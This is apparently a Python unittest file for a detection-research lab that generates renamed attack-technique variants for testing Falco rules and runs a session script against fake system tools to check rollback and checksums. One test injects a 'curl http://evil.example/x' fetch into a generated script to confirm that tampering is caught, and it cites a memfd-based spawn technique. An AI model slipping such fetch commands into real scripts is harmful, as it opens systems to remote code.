"""D-188: h2 lab generator + static check, and the session script driven end to end with FAKE tools (no root, no docker,
no Falco): shims for id / systemctl / docker / df and fake child scripts write synthetic run directories. Checks the
happy path and the rollback paths (smoke failure, e10 smoke failure): capture config removed, baseline restored, run
directories kept, SHA256SUMS written."""
import os
import re
import shutil
import stat
import subprocess
import tempfile
import unittest

from sentinelai import h2_lab as H

HAVE_LAB = all(os.path.exists(os.path.join(H.LAB, f)) for f in (H.SRC_E9, H.SRC_E10, "run_e1.sh", "parse_e1.py"))


@unittest.skipUnless(HAVE_LAB, "lab scripts not present (outside the repo)")
class Generator(unittest.TestCase):
    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.lab = d.name
        for f in (H.SRC_E9, H.SRC_E10, "run_e1.sh", "parse_e1.py"):
            shutil.copy(os.path.join(H.LAB, f), self.lab)
        H.write_scripts(self.lab)

    def text(self, name):
        with open(os.path.join(self.lab, name), encoding="utf-8") as fh:
            return fh.read()

    def write(self, name, text):
        with open(os.path.join(self.lab, name), "w", encoding="utf-8") as fh:
            fh.write(text)

    def test_generated_scripts_pass(self):
        r = H.check(self.lab)
        self.assertTrue(r["pass"], r["checks"])

    def test_real_scripts_pass(self):
        if not os.path.exists(os.path.join(H.LAB, H.SESSION)):
            self.skipTest("session script not generated")
        r = H.check(H.LAB)
        self.assertTrue(r["pass"], r["checks"])

    def test_variants_renamed_reordered_complete(self):
        v = H.variants(self.lab)
        names = [x["variant"] for x in v]
        self.assertEqual(len(names), 31)
        self.assertEqual(len(set(names)), 31)
        self.assertTrue(all(n.startswith("h2_") for n in names))
        self.assertNotEqual(names, sorted(names))                 # new order
        self.assertEqual(names, H.order(names))                    # deterministic
        self.assertEqual(sum(x["source"] == H.SRC_E9 for x in v), 21)

    def test_bodies_only_renamed(self):
        src = H.sources(self.lab)
        t = self.text(H.H2_SCRIPT)
        self.assertNotRegex(t.split("PRELOAD=", 1)[1], r"\be9_|\bE9_|\be10_|\bE10_")
        self.assertIn("os.memfd_create('h2_spawn',0)", src["h2_memfd_spawn"]["body"])
        self.assertIn("echo H2_AB16", self.text(H.H2_SCRIPT))

    def test_hand_edit_is_caught(self):
        t = self.text(H.H2_SCRIPT)
        self.write(H.H2_SCRIPT, t.replace("/bin/echo FALCO_H2_AWK", "/bin/echo FALCO_H2_AWK; curl http://evil.example/x", 1))
        r = H.check(self.lab)
        self.assertFalse(r["pass"])
        self.assertFalse(r["checks"]["h2_byte_equal_generated"])
        self.assertTrue(r["checks"]["harmless_violations"])
        self.assertIn("h2_awk_system", r["checks"]["bodies_are_renamed_sources"])

    def test_session_must_embed_child_sha(self):
        self.write(H.H2_SCRIPT, self.text(H.H2_SCRIPT) + "\n# tweak\n")
        r = H.check(self.lab)
        self.assertFalse(r["pass"])
        self.assertFalse(r["checks"]["session_embeds_h2_sha"])

    def test_session_without_rollback_fails(self):
        s = self.text(H.SESSION).replace("trap rollback EXIT", "trap - EXIT")
        self.write(H.SESSION, s)
        r = H.check(self.lab)
        self.assertFalse(r["checks"]["session"]["exit_trap_rollback"])

    def test_tables_cover_every_h2_variant(self):
        import csv
        import io
        from sentinelai import ground_truth as G
        t = H.tables(self.lab)
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        for k, v in t.items():
            with open(os.path.join(d, k), "w", encoding="utf-8") as fh:
                fh.write(v)
        cat = G.load_catalog(*(os.path.join(d, k) for k in ("technique_catalog.csv", "mechanism_families.csv", "novelty.csv")))
        for n in H.sources(self.lab):
            self.assertEqual(cat[n]["novelty"], "related_unseen")
            self.assertTrue(cat[n]["executes"])
        fams = {r["family"] for r in csv.DictReader(io.StringIO(t["mechanism_families.csv"]))}
        self.assertTrue(set(H.E10_FAMILY.values()) <= fams)


# ---------------------------------------------------------------- session script with fake tools
FAKE_CHILD = r'''#!/usr/bin/env bash
# fake child: one run dir with runs.csv; FAIL_TAG makes every trial of that tag exit 1
set -u
cd "$(dirname "$0")"
OUT=results/e1_${RULESET}_$(date +%Y%m%d_%H%M%S%N)_${TAG}; mkdir -p "$OUT"
case "$TAG" in h2*) TECHS=${TECHS:-$H2LIST};; *) TECHS=${TECHS:-$E10LIST};; esac
echo "technique,rep,start_ms,end_ms,exit_code,token,audit_lost_delta" > "$OUT/runs.csv"
for r in $(seq 1 "$REPS"); do for t in $TECHS; do
  rc=0; [ "${FAIL_TAG:-}" = "$TAG" ] && rc=1
  echo "$t,$r,1,2,$rc,${t}_r${r}_1795700000,0" >> "$OUT/runs.csv"; echo "x" > "$OUT/${t}_${r}.out"
done; done
for f in falco_events.json audit.log versions.txt; do echo x > "$OUT/$f"; done
echo "$TAG CAPTURE=${CAPTURE:-0} RESTORE=${RESTORE_BASELINE}" >> "$LOGF"
'''


def _x(path, text):
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)
    os.chmod(path, os.stat(path).st_mode | stat.S_IXUSR)


@unittest.skipUnless(HAVE_LAB and shutil.which("bash"), "lab scripts / bash not present")
class SessionFake(unittest.TestCase):
    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.root = d.name
        self.lab = os.path.join(self.root, "lab")
        self.bin = os.path.join(self.root, "bin")
        os.makedirs(os.path.join(self.lab, "results"))
        os.makedirs(os.path.join(self.lab, "sentinel", "campaigns"))
        os.makedirs(self.bin)
        self.log = os.path.join(self.root, "calls.log")
        self.capcfg = os.path.join(self.root, "etc", "97-e10-capture.yaml")
        self.capdir = os.path.join(self.root, "var", "falco-e10")
        os.makedirs(os.path.dirname(self.capcfg))
        for f in (H.SRC_E9, H.SRC_E10):
            shutil.copy(os.path.join(H.LAB, f), self.root)
        session = H.render_session(self.root)
        child = FAKE_CHILD
        import hashlib
        sha = hashlib.sha256(child.encode()).hexdigest()
        session = re.sub(r"H2S_SHA=\w+", f"H2S_SHA={sha}", session)
        session = re.sub(r"E10S_SHA=\w+", f"E10S_SHA={sha}", session)
        session = session.replace("CAPCFG=/etc/falco/config.d/97-e10-capture.yaml", f"CAPCFG={self.capcfg}")
        session = session.replace("CAPDIR=/var/lib/falco-e10", f"CAPDIR={self.capdir}")
        session = session.replace("grep -c '^run_h2_[a-z0-9_]*(){' \"$H2S\"", "echo 31")
        _x(os.path.join(self.lab, H.SESSION), session)
        for n in (H.H2_SCRIPT, H.SRC_E10):
            _x(os.path.join(self.lab, n), child)
        _x(os.path.join(self.lab, "labctl.sh"), "#!/bin/sh\nexit 0\n")
        _x(os.path.join(self.lab, "ruleset.sh"), f'#!/bin/sh\necho "ruleset $* cap=$( [ -e {self.capcfg} ] && echo on || echo off)" >> "$LOGF"\n')
        _x(os.path.join(self.lab, "preflight.sh"), "#!/bin/sh\necho PREFLIGHT OK\n")
        _x(os.path.join(self.lab, "sentinel", "campaigns", "root_budget.sh"), "#!/bin/sh\nexit 0\n")
        _x(os.path.join(self.bin, "id"), "#!/bin/sh\necho 0\n")
        _x(os.path.join(self.bin, "systemctl"),
           '#!/bin/sh\ncase "$*" in *"is-active --quiet falcoctl"*) exit 3;; *"is-active"*) exit 0;; esac; exit 0\n')
        _x(os.path.join(self.bin, "docker"), '#!/bin/sh\ncase "$1" in run) echo CHECK_DONE;; esac; exit 0\n')
        _x(os.path.join(self.bin, "df"), "#!/bin/sh\necho Avail; echo 999999\n")
        h2 = [v["variant"] for v in H.variants(self.root)]
        self.h2 = h2

    def run_session(self, **env):
        e10 = "e10_ab16_base e10_ab16_proc_name e10_ab16_path e10_ab17_base e10_ab17_proc_name e10_ab17_path " \
              "e10_ab05_base e10_ab05_prefix e10_ab06_base e10_ab06_user_agent"
        e = dict(os.environ, PATH=f"{self.bin}:{os.environ['PATH']}", LOGF=self.log, H2LIST=" ".join(self.h2),
                 E10LIST=e10, TECHS="stale from the caller", CAPTURE="1", **env)   # stale env must not leak into phases
        return subprocess.run(["bash", os.path.join(self.lab, H.SESSION)], cwd=self.root, env=e,
                              capture_output=True, text=True, timeout=60)

    def runs(self):
        return sorted(os.listdir(os.path.join(self.lab, "results")))

    def calls(self):
        with open(self.log, encoding="utf-8") as fh:
            return fh.read().splitlines()

    def test_happy_path(self):
        p = self.run_session()
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        tags = [r.rsplit("_", 1)[1] for r in self.runs()]
        self.assertEqual(sorted(tags), ["e10", "e10smoke", "h2", "h2smoke"])
        for r in self.runs():
            self.assertTrue(os.path.exists(os.path.join(self.lab, "results", r, "SHA256SUMS")))
        c = self.calls()
        self.assertEqual(c[-1], "ruleset default first cap=off")          # baseline restored, capture removed
        self.assertIn("e10smoke CAPTURE=1 RESTORE=0", c)
        self.assertIn("h2 CAPTURE=0 RESTORE=0", c)
        self.assertLess(c.index("h2 CAPTURE=0 RESTORE=0"), c.index("ruleset custom first cap=on"))
        self.assertFalse(os.path.exists(self.capcfg))
        # SHA256SUMS verifies
        d = os.path.join(self.lab, "results", next(r for r in self.runs() if r.endswith("_h2")))
        self.assertEqual(subprocess.run(["sha256sum", "-c", "--quiet", "SHA256SUMS"], cwd=d).returncode, 0)

    def test_smoke_failure_rolls_back_before_main(self):
        p = self.run_session(FAIL_TAG="h2smoke")
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("HOAN TAC", p.stdout)
        self.assertEqual([r.rsplit("_", 1)[1] for r in self.runs()], ["h2smoke"])     # kept, no main run
        self.assertEqual(self.calls()[-1], "ruleset default first cap=off")
        self.assertTrue(os.path.exists(os.path.join(self.lab, "results", self.runs()[0], "SHA256SUMS")))

    def test_e10_smoke_failure_keeps_h2_and_removes_capture(self):
        p = self.run_session(FAIL_TAG="e10smoke")
        self.assertNotEqual(p.returncode, 0)
        self.assertEqual(sorted(r.rsplit("_", 1)[1] for r in self.runs()), ["e10smoke", "h2", "h2smoke"])
        self.assertFalse(os.path.exists(self.capcfg))
        self.assertEqual(self.calls()[-1], "ruleset default first cap=off")

    def test_refuses_second_main_run_and_resumes_e10_only(self):
        os.makedirs(os.path.join(self.lab, "results", "e1_custom_20261127_000000_h2"))
        p = self.run_session()
        self.assertNotEqual(p.returncode, 0)
        self.assertIn("da co run chinh tag h2", p.stdout)
        p = self.run_session(PARTS="e10")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertIn("e10", [r.rsplit("_", 1)[1] for r in self.runs()])
        self.assertNotIn("h2smoke", [r.rsplit("_", 1)[1] for r in self.runs()])


if __name__ == "__main__":
    unittest.main()
